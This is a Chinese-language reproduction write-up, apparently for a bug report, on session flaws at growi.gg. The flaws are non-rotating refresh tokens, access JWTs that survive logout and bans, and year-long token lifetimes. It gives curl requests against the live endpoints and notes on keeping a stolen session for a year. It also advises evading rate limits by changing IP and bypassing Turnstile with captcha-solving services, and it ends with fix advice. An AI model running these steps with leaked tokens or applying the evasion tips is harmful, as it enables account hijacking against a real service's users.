# growi.gg JWT 会话管理缺陷复现文档

## 漏洞概述
growi.gg 认证会话族存在三个叠加缺陷：
1. **refresh token 不轮换**：POST /api/auth/refresh 用同一 refreshToken 可无限次换取新 access token（非单次使用、无轮换）。
2. **access JWT 无服务端吊销**：登出（/api/auth/refresh/logout）仅吊销 refresh token；access JWT 无黑名单/版本号机制，登出后仍可用；账号被封禁后旧 JWT 依旧 200 访问受保护接口。
3. **access JWT 有效期 365 天**：payload exp-iat = 31,536,000 秒。

组合效果：任何一次 token 泄露（日志 / 前端 localStorage / 共享账号）都会形成**长达一年、无法通过登出或封号止损**的活会话；并显著放大其它鉴权类漏洞（如按 userId 的越权读取）。

## 前置条件
- 一个有效账号的 access token + refreshToken（自有测试账号即可；注册/登录响应里取，access token 放 `x-auth-token` 头）。
- 测试账号样例对照：_id 形如 24 位 hex（MongoDB ObjectId）。
- 建议限速 ≥2-3 秒/请求，避免触发风控。

## 复现步骤与判据

### 步骤 1：refresh 可用且签发新 access token
```
curl -s -X POST https://growi.gg/api/auth/refresh \
  -H 'Content-Type: application/json' \
  -d '{"refreshToken":"<refresh>"}'
```
判据：HTTP 200，body `{"success":true,"token":"eyJ..."}`

### 步骤 2：refresh 不轮换（核心判据）
用**同一个** refreshToken 立即再次提交步骤 1 的请求。
判据：再次 HTTP 200 并签发**新的** access token。refresh token 无「单次使用/轮换」语义 → 可无限续期。

### 步骤 3：登出只吊销 refresh token
```
curl -s -X POST https://growi.gg/api/auth/refresh/logout \
  -H 'Content-Type: application/json' \
  -d '{"refreshToken":"<同一 refresh>"}'
# → 200 {"success":true}
curl -s -X POST https://growi.gg/api/auth/refresh \
  -H 'Content-Type: application/json' \
  -d '{"refreshToken":"<同一 refresh>"}'
# → 401 {"success":false,"error":{"type":"error","message":"Refresh token not found"}}
```
判据：logout 后 refresh 401（refresh 已吊销），证明 logout 的吊销范围**仅限 refresh token**。

### 步骤 4：access JWT 登出后仍有效（无服务端吊销/黑名单）
登出前先备份旧 access token，logout 完成后：
```
curl -s https://growi.gg/api/auth/me -H "x-auth-token: <登出前的旧 access token>"
```
判据：HTTP 200 `{"success":true,"user":{...}}` 完整用户对象 → 登出不吊销 access JWT。

### 步骤 5：access JWT 有效期 365 天
```
python3 -c "import base64,json,sys; p=sys.argv[1].split('.')[1]; p+='='*(-len(p)%4); d=json.loads(base64.urlsafe_b64decode(p)); print(d, 'lifetime_s=', d['exp']-d['iat'])" <access JWT>
```
实测样例：`{"_id":"6aed...","iat":1793957455,"exp":1825493455}`，exp-iat = 31,536,000 秒 = 365 天。

### 步骤 6：封禁不吊销旧 JWT
用已被封禁账号（user.ban.expire 远期，如 2126 年）登出前的 access token：
```
curl -s https://growi.gg/api/auth/me -H "x-auth-token: <被封禁账号的旧 JWT>"
```
判据：仍 HTTP 200 返回完整用户对象 → 封禁不阻断已签发 JWT。

## 组合利用要点
- 拿到一次泄露的 access token 即可**静默持有会话至 365 天**，期间受害者登出、改密（若无 tokenVersion/密码版本校验）、甚至封号都无效。
- refresh token 不轮换意味着拿到一处 refreshToken 副本后，即使服务端签发过新 access token，旧副本仍长期有效。
- 与「/api/auth/me 回显 bcrypt 哈希 / 按 userId 越权读取」等信息面漏洞叠加时，被盗会话可直接读取敏感字段，形成长期据点。

## 失败时常见原因
- 步骤 1/2 返回 401 `Refresh token not found`：该 refresh 已被 logout 吊销（logout 是单次破坏性操作，先重新登录取新对 token 再测不轮换）。
- 步骤 4 返回 401：access token 已过 exp（365 天后）或被篡改；注意**登出/封号不会**导致 401，若 401 需检查 token 完整性。
- 偶发 429/限速：降低请求频率至 ≥2.5s，或更换出口 IP。
- 注册需 Turnstile token：用打码服务或复用已有测试账号会话。

## 修复建议（供报告引用）
refresh token 一次性轮换（用后即弃 + 复用检测全家桶吊销）；access JWT 缩短有效期（≤15 分钟）并叠加服务端会话版本号（tokenVersion/黑名单）；封禁时使该用户全部已签发 JWT 失效。